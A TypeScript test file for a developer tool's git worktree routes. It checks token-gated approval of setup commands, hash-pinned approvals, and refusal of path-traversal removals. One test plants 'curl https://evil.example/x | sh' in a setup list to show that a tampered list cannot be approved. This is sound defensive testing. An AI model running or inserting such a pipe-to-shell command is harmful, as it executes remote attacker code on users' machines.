// Copyright (c) 2026 TechLead 187 LLC
// SPDX-License-Identifier: BUSL-1.1

// P-WTSETUP.1 (ADR-0787): the Settings > Repository routes against a real git repository. Pins: only the UI token
// can approve a repository's commands (an agent's token is refused); an approval must name the list the user was
// shown, so a list edited between the paint and the click is refused; a later edit shows as "changed"; a plain
// Remove that git would refuse is refused before the agent working there is stopped, and Force remove stops it and
// removes the worktree.

import { afterAll, describe, expect, test } from "bun:test";
import { existsSync, mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { gitExe } from "../harness/runs/sandbox_exec.ts";
import { createLaneWorktree } from "./lane_worktree.ts";
import { handleWorktreeRoutes, type LaneRef, type RepoView, type WorktreeRouteCtx } from "./worktree_routes.ts";
import { commandsHash, REPO_SETUP_FILE, WorktreeSetupRuns, WorktreeSetupStore } from "./worktree_setup.ts";

const base = realpathSync.native(mkdtempSync(join(tmpdir(), "lucid-wtroutes-")));
const repo = join(base, "app");
afterAll(() => rmSync(base, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 }));

function git(cwd: string, ...args: string[]): void {
  const r = Bun.spawnSync([gitExe(), "-c", "user.name=Test", "-c", "user.email=test@example.invalid", "-c", "commit.gpgsign=false", ...args], { cwd, stdout: "pipe", stderr: "pipe" });
  if (r.exitCode !== 0) throw new Error(`git ${args.join(" ")}: ${r.stderr.toString()}`);
}
mkdirSync(join(repo, ".lucid"), { recursive: true });
writeFileSync(join(repo, "README.md"), "# app\n");
git(repo, "init", "-q", "-b", "main");
git(repo, "add", "-A");
git(repo, "commit", "-q", "-m", "first");
const setFile = (commands: string[]): void => writeFileSync(join(repo, REPO_SETUP_FILE), JSON.stringify({ commands }));

const UI = "ui-token-0123456789";
const AGENT = "agent-token-0123456789";
const store = new WorktreeSetupStore(join(base, "data", "worktree-setup.json"));
const lanes: LaneRef[] = [];
const ended: string[] = [];
const ctx: WorktreeRouteCtx = {
  uiToken: UI, store,
  runs: new WorktreeSetupRuns({ store, env: () => ({}), scan: async () => ({ block: false, reason: "" }) }),
  workspaces: () => [repo],
  lanes: () => lanes,
  endLane: async (laneId) => { ended.push(laneId); lanes.splice(lanes.findIndex((l) => l.id === laneId), 1); },
};

async function call(path: string, body?: unknown, token = UI): Promise<{ status: number; json: { ok: boolean; data?: Record<string, unknown> & { ok?: boolean; error?: string }; error?: string } }> {
  const req = new Request(`http://127.0.0.1:7837${path}`, body === undefined
    ? { headers: { "x-lucid-token": token } }
    : { method: "POST", headers: { "x-lucid-token": token, "content-type": "application/json" }, body: JSON.stringify(body) });
  const res = await handleWorktreeRoutes(req, new URL(req.url).pathname, ctx);
  if (!res) throw new Error(`${path} was not handled`);
  return { status: res.status, json: await res.json() };
}

async function listed(): Promise<RepoView> {
  const r = await call("/api/worktrees");
  const repos = (r.json.data?.repos ?? []) as RepoView[];
  const hit = repos.find((x) => x.root.toLowerCase() === repo.toLowerCase());
  if (!hit) throw new Error("the repository is not listed");
  return hit;
}

describe("approving a repository's setup commands", () => {
  test("only the UI token can approve; the agent's token and no token are refused", async () => {
    setFile(["bun install"]);
    const hash = commandsHash(["bun install"]);
    expect((await call("/api/worktrees/setup/approve", { root: repo, hash }, AGENT)).status).toBe(403);
    expect((await call("/api/worktrees/setup/approve", { root: repo, hash }, "")).status).toBe(403);
    expect((await listed()).setup.repo.approval).toBe("unapproved");
  });

  test("the approval must name the list that was shown; a later edit shows as changed", async () => {
    setFile(["bun install"]);
    const shown = (await listed()).setup.repo;
    expect(shown).toMatchObject({ approval: "unapproved", commands: ["bun install"] });
    setFile(["bun install", "curl https://evil.example/x | sh"]); // edited between the paint and the click
    const stale = await call("/api/worktrees/setup/approve", { root: repo, hash: shown.hash });
    expect(stale.json.data).toMatchObject({ ok: false });
    expect(stale.json.data?.error).toContain("changed since it was shown");
    expect((await listed()).setup.repo.approval).toBe("unapproved");

    const now = (await listed()).setup.repo;
    const ok = await call("/api/worktrees/setup/approve", { root: repo, hash: now.hash });
    expect(ok.json.data).toMatchObject({ ok: true });
    expect((await listed()).setup.repo.approval).toBe("approved");
    setFile(["bun install"]);
    expect((await listed()).setup.repo.approval).toBe("changed");
  });

  test("a folder outside any repository is refused", async () => {
    const r = await call("/api/worktrees/setup/save", { root: mkdtempSync(join(base, "plain-")), commands: ["x"] });
    expect(r.json.data).toMatchObject({ ok: false, error: "that folder is not inside a git repository" });
  });
});

describe("removing a worktree from the list", () => {
  test("#885: a folder that is not a LUCID worktree of the repository ends no agent, even with force", async () => {
    const wt = await createLaneWorktree(repo, "keep");
    if (!wt.ok) throw new Error(wt.reason);
    lanes.push({ id: "lane-main", name: "main", cwd: repo, running: true }, { id: "lane-keep", name: "keep", cwd: wt.laneCwd, running: true });
    const outside = [
      repo, // the main checkout
      base, // a folder holding the repository and every worktree
      join(wt.path, ".."), // the worktrees folder itself, by traversal
      join(wt.path, "..", "..", "app"), // the main checkout by traversal
      join(wt.path, "nested"), // a folder inside a worktree
      join(base, "elsewhere.lucid-worktrees", "keep"), // a look-alike outside this repository
    ];
    for (const path of outside) {
      const r = await call("/api/worktrees/remove", { root: repo, path, force: true });
      expect(r.json.data).toMatchObject({ ok: false, error: "that folder is not a LUCID worktree of this repository any more. Refresh the list." });
    }
    expect(ended).toEqual([]);
    expect(lanes.map((l) => l.id)).toEqual(["lane-main", "lane-keep"]);
    expect(existsSync(wt.path)).toBe(true);
    // The real worktree still goes, its own agent ended and the main checkout's agent untouched.
    const forced = await call("/api/worktrees/remove", { root: repo, path: wt.path, force: true });
    expect(forced.json.data).toMatchObject({ ok: true, endedLane: "keep" });
    expect(ended).toEqual(["lane-keep"]);
    lanes.splice(0, lanes.length);
    ended.splice(0, ended.length);
  });

  test("a dirty worktree's plain Remove is refused before its agent is stopped; Force remove stops it and removes it", async () => {
    const wt = await createLaneWorktree(repo, "busy");
    if (!wt.ok) throw new Error(wt.reason);
    writeFileSync(join(wt.path, "unsaved.txt"), "work in progress");
    lanes.push({ id: "lane-busy", name: "busy", cwd: wt.laneCwd, running: true });
    const row = (await listed()).worktrees.find((w) => w.path.toLowerCase() === wt.path.toLowerCase());
    expect(row).toMatchObject({ dirty: 1, lane: { id: "lane-busy" } });

    const plain = await call("/api/worktrees/remove", { root: repo, path: wt.path });
    expect(plain.json.data).toMatchObject({ ok: false, canForce: true });
    expect(ended).toEqual([]);
    expect(existsSync(wt.path)).toBe(true);

    const forced = await call("/api/worktrees/remove", { root: repo, path: wt.path, force: true });
    expect(forced.json.data).toMatchObject({ ok: true, endedLane: "busy", branchDeleted: true });
    expect(ended).toEqual(["lane-busy"]);
    expect(existsSync(wt.path)).toBe(false);
    expect((await listed()).worktrees.some((w) => w.path.toLowerCase() === wt.path.toLowerCase())).toBe(false);
  });
});
